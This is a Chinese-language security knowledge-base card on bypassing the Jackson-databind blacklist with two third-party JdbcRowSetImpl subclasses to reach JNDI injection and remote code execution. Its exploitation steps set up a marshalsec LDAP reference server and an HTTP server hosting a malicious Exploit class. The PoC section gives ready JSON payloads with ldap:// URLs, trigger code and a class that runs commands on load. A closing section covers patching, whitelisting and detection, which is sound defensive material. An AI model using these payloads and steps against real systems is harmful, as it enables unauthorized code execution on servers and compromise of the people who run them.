---
id: web-java-deserialization-jackson-thirdparty-jdbcrowsetimpl-jndi-blacklist-bypass
title: Jackson-databind 黑名单绕过两则：com.nqadmin.rowset.JdbcRowSetImpl 与 org.arrah.framework.rdbms.UpdatableJdbcRowsetImpl 的 setDataSourceName+setAutoCommit→connect JNDI 注入 RCE
type: scenario
domain: web
path: web/java/deserialization/jackson
technique: jackson-default-typing-thirdparty-jdbcrowsetimpl-setdatasourcename-setautocommit-connect-jndi
tags:
- java
- deserialization
- jackson
- jndi
- blacklist-bypass
- jdbcrowset
- ldap
- rce
cve: []
severity: high
confidence: high
affected_versions: jackson-databind < 2.9.10.4、< 2.8.11.6、< 2.7.9.7
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:09:21+08:00'
  notes: 已对照原文核对：com.nqadmin.rowset.JdbcRowSetImpl 与 org.arrah.framework.rdbms.UpdatableJdbcRowsetImpl 均继承 BaseRowSet；setDataSourceName 进 else super.setDataSourceName 仅存 dataSource，setAutoCommit 时 conn 为 null 调 connect()，connect 内 new InitialContext().lookup(this.getDataSourceName()) 触发 JNDI，与原文代码及截图04/07/08/15一致；两则 POC 截图03/11均显示 LDAPRefServer 重定向 Exploit.class、HTTP 200 与计算器弹出，证明链已打通。原文未给出具体 CVE 编号（标题为 CVE-2020-xxxx），卡片 cve 留空不猜测；affected_versions 按原文影响范围归一。注意原文自身存在矛盾：影响范围写 before 2.9.10.4，但环境与复现用的是 2.9.10.4，卡片已如实保留原文区间并在 PoC 说明该环境，未做外部推断。dedup 与 Tomcat DBCP/Logback JNDI 卡类与 setter 均不同，判 new。未在真实目标复测。
url: /docs/web/java/deserialization/jackson/web-java-deserialization-jackson-thirdparty-jdbcrowsetimpl-jndi-blacklist-bypass/
draft: false
kb_aliases:
- Jackson databind 第三方 JdbcRowSetImpl
- nqadmin jdbcrowsetimpl gadget
- arrah UpdatableJdbcRowsetImpl gadget
- Jackson JNDI 黑名单绕过
- enableDefaultTyping JNDI RCE
---

## 一句话结论

当应用启用 Jackson `enableDefaultTyping()`（或等价多态类型）并用 `ObjectMapper.readValue()` 处理不可信 JSON，且 classpath 中存在 `com.nqadmin.rowset.JdbcRowSetImpl`（jdbcrowsetimpl 1.0.1）或 `org.arrah.framework.rdbms.UpdatableJdbcRowsetImpl`（profiler-core 6.1.7）这类第三方 `JdbcRowSetImpl` 子类时，可用 `["<类名>", {"dataSourceName":"ldap://attacker/Exploit","autoCommit":"true"}]` 实例化：`setDataSourceName` 只把 URL 存进父类 `BaseRowSet.dataSource`，随后 `setAutoCommit` 因连接为空调用 `connect()`，其中 `new InitialContext().lookup(this.getDataSourceName())` 触发 JNDI 注入，加载远程恶意类执行代码——两个类都绕过当时 Jackson-databind 的黑名单（原文两则复现均弹出计算器）。

## 原理

- **Jackson 多态默认类型**：`enableDefaultTyping()` 允许 JSON 用 `["全限定类名", {属性...}]` 指定实例化类型，Jackson 会调用对应 setter 填充属性。防护依赖黑名单，只拦截已知危险类；任何“未被列入黑名单、但内部能走到危险 sink”的类/子类都能绕过。
- **两个第三方 gadget**：
  - `com.nqadmin.rowset.JdbcRowSetImpl`（依赖 `com.nqadmin.rowset:jdbcrowsetimpl:1.0.1`）；
  - `org.arrah.framework.rdbms.UpdatableJdbcRowsetImpl`（依赖 `org.arrahtec:profiler-core:6.1.7`）。
  二者都是 `javax.sql.rowset.BaseRowSet` 的子类，利用链完全一致。
- **第一个参数只在“存值”**：POC 先传 `dataSourceName`。子类重写的 `setDataSourceName` 中，因初始 `getDataSourceName()` 为 null 而进入 else 分支，调用 `super.setDataSourceName(name)`；`BaseRowSet.setDataSourceName` 只执行 `dataSource = name;`（空串才抛异常），本身没有危险动作。URL 被保存下来。
- **autoCommit 触发 connect**：随后 Jackson 处理 `autoCommit` 属性，调用 `setAutoCommit(boolean)`。此时 `conn` 字段为 null，进入 else：`this.conn = this.connect();`。
- **connect 中的 JNDI sink**：`connect()` 在 `this.getDataSourceName() != null` 时执行 `Context ctx = new InitialContext(); DataSource ds = (DataSource)ctx.lookup(this.getDataSourceName());`——`dataSourceName` 完全可控，`InitialContext.lookup()` 会向攻击者指定的 LDAP/RMI 地址请求，低版本 JDK 可从 LDAP 引用远程加载 `Exploit.class`，其静态初始化块执行 `Runtime.getRuntime().exec(...)`；即使不允许远程 codebase，也可改用本地 gadget 的 JNDI 利用。
- **触发顺序**：两个 setter 的调用顺序由 JSON 字段顺序决定（原文 payload 中 `dataSourceName` 在前、`autoCommit` 在后），保证 connect 时 URL 已就位。
- **为什么算绕过**：Jackson 黑名单维护的是 `com.sun.rowset.JdbcRowSetImpl` 等已知类；第三方依赖里同名/相似的子类不在名单内，且其 setter 语义与原生 JdbcRowSetImpl 相同，故同样能到 JNDI lookup。

## 触发条件

- 应用使用 `ObjectMapper` 并开启 `enableDefaultTyping()`（或 `@JsonTypeInfo` 等允许攻击者指定类型的多态反序列化），对不可信 JSON 调用 `readValue`。
- classpath 中存在 `com.nqadmin.rowset:jdbcrowsetimpl:1.0.1` 或 `org.arrahtec:profiler-core:6.1.7`（或其它带同类 `JdbcRowSetImpl` 子类的第三方库）。
- jackson-databind 版本处于受影响范围：< 2.9.10.4、< 2.8.11.6、< 2.7.9.7。
- JDK 较低或未禁用 JNDI 远程加载（如 8u191 之前；或 `com.sun.jndi.ldap.object.trustURLCodebase=true`），攻击者可提供 LDAP/RMI 服务与托管恶意 class 的 HTTP 服务。
- 网络可达：目标到攻击者 LDAP/RMI/HTTP 的出口未被阻断。

## 利用步骤

1. 准备恶意类 `Exploit`（静态块执行命令），编译得到 `Exploit.class`。
2. 在 class 文件目录启动 HTTP 服务（如 `python -m SimpleHTTPServer 4444`）。
3. 用 marshalsec 启动 LDAP 引用服务指向该 HTTP：`java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer http://<attacker>:4444/#Exploit 1099`。
4. 向目标的 JSON 解析入口提交多态 payload（两个 gadget 任选其一）。
5. 目标 `readValue` 时依次调用 `setDataSourceName` → `setAutoCommit` → `connect()` → `InitialContext.lookup("ldap://...")`；LDAP 引用回连 HTTP 下载 `Exploit.class` 并实例化，静态块执行命令。
6. 观察 LDAP/HTTP 日志与命令执行结果（原文弹出计算器）验证；授权测试范围内使用无害命令。

## PoC

两个 gadget 的 payload（取决于目标 classpath 存在哪一个依赖）：

```text
["com.nqadmin.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://127.0.0.1:1099/Exploit","autoCommit":"true"}]
```

```text
["org.arrah.framework.rdbms.UpdatableJdbcRowsetImpl",{"dataSourceName":"ldap://127.0.0.1:1099/Exploit","autoCommit":"true"}]
```

触发代码：

```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
mapper.readValue(payload, Object.class);
```

恶意类：

```java
public class Exploit {
    static { try { Runtime.getRuntime().exec("calc"); } catch (Exception e) { e.printStackTrace(); } }
}
```

依赖（二选一）：`com.nqadmin.rowset:jdbcrowsetimpl:1.0.1` 或 `org.arrahtec:profiler-core:6.1.7`；另需 `javax.transaction:jta:1.1`。说明：原文在 jackson-databind 2.9.10.4 环境复现，两个 gadget 均成功执行 calc；未在真实目标复跑。

## 变体与关联

- **JNDI sink 同型 gadget**：任何含“可控 dataSource/jndi 名称 + 自动触发 lookup/connect”的类都可替代，例如 Jackson 已有的 `ch.qos.logback.core.db.JNDIConnectionSource`（`jndiLocation` getter lookup）、Tomcat DBCP `PerUserPoolDataSource`、`org.apache.tomcat.dbcp.dbcp2` 等，见 `[[web-java-deser-jackson-logback-jndiconnectionsource-lookup]]`、`[[web-java-deser-jackson-cve-2020-36186-tomcat-dbcp-peruserpooldatasource-jndi]]`；WebLogic `UniversalExtractor` 的 `JdbcRowSetImpl` 链见 `[[web-java-component-weblogic-cve-2020-14645-universalextractor-jdbcrowset-jndi]]`。
- **其它框架的同名 gadget**：Fastjson AutoType 下的 `JdbcRowSetImpl` 是同类 JNDI 链，见 `[[web-java-deser-fastjson-jdbc-rowset]]` 与 `[[web-java-deser-fastjson-cloudweb-updateuisetup-jdbcrowset-jndi]]`；本卡特有的是 Jackson 侧两个第三方子类绕过黑名单。
- **利用面升级**：JDK 高版本禁止远程 codebase 时，可用本地 gadget（如 Tomcat/EL 等）配合 JNDI 完成二次利用，或改用 LDAP 返回本地反序列化 payload；本文只覆盖远程类加载路径。
- **探测点**：所有接受 JSON 的接口在开启默认类型时都可能受影响；黑名单绕过类通常来自依赖树中的冷门第三方库，排查时需枚举 classpath 中所有 `JdbcRowSetImpl` 子类。

## 检测与防御

- **修复**：升级 jackson-databind 到 ≥2.9.10.4、≥2.8.11.6、≥2.7.9.7 的对应分支；升级 JDK（8u191+ 默认关闭 JNDI 远程 codebase）并显式设置 `com.sun.jndi.ldap.object.trustURLCodebase=false`、`com.sun.jndi.rmi.object.trustURLCodebase=false`。
- **代码层**：禁止 `enableDefaultTyping()`；如必须多态，使用 `PolymorphicTypeValidator` 白名单（如 `BasicPolymorphicTypeValidator` 限定包名），不要依赖黑名单；对外部 JSON 使用 DTO 固定类型。
- **依赖治理**：排查并移除不必要的 `jdbcrowsetimpl`、`profiler-core` 等第三方库；对依赖树做 Jackson gadget 扫描。
- **检测**：JSON 请求中出现 `["<全限定类名>"` 数组形式、`dataSourceName`/`autoCommit`/`jndiLocation` 等属性；目标进程发起 LDAP/RMI 外连或下载 `.class`；`InitialContext.lookup` 调用栈；JNDI 相关 DNS/HTTP 回调。
- **网络层**：限制服务器到内网/互联网的 LDAP(389/636)、RMI(1099) 等出站访问；Java 序列化过滤器（JEP 290）作为纵深防御。
